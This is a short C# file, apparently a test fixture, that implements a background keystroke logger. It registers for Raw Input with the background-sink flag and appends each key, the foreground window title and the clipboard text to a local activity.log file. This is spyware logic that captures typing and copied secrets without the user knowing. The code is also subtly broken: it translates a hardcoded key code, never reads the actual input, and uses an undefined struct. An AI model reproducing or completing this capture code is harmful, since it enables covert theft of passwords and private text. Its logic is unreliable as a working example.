using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Windows.Forms;

// Synthetic regression fixture: background Raw Input keystroke sink that also
// records the foreground window title and the clipboard text.
static class ActivityCapture
{
    [DllImport("user32.dll")] static extern bool RegisterRawInputDevices(RAWINPUTDEVICE[] devices, uint count, uint size);
    [DllImport("user32.dll")] static extern uint GetRawInputData(IntPtr raw, uint command, IntPtr data, ref uint size, uint headerSize);
    [DllImport("user32.dll")] static extern int ToUnicodeEx(uint vkey, uint scan, byte[] state, StringBuilder chars, int count, uint flags, IntPtr layout);
    [DllImport("user32.dll")] static extern IntPtr GetForegroundWindow();
    [DllImport("user32.dll", CharSet = CharSet.Unicode)] static extern int GetWindowText(IntPtr hwnd, StringBuilder text, int count);

    static void Start(IntPtr hwnd)
    {
        var keyboard = new RAWINPUTDEVICE { UsagePage = 1, Usage = 6, Flags = 0x100, Target = hwnd };
        RegisterRawInputDevices(new[] { keyboard }, 1, (uint)Marshal.SizeOf(typeof(RAWINPUTDEVICE)));
    }

    static void OnInput(IntPtr handle)
    {
        uint size = 0;
        GetRawInputData(handle, 0x10000003, IntPtr.Zero, ref size, 24);
        var chars = new StringBuilder(4);
        ToUnicodeEx(0x41, 0x1E, new byte[256], chars, chars.Capacity, 4, IntPtr.Zero);
        var title = new StringBuilder(256);
        GetWindowText(GetForegroundWindow(), title, title.Capacity);
        string clip = Clipboard.GetText();
        File.AppendAllText("activity.log", title + "\t" + chars + "\t" + clip + "\n");
    }
}
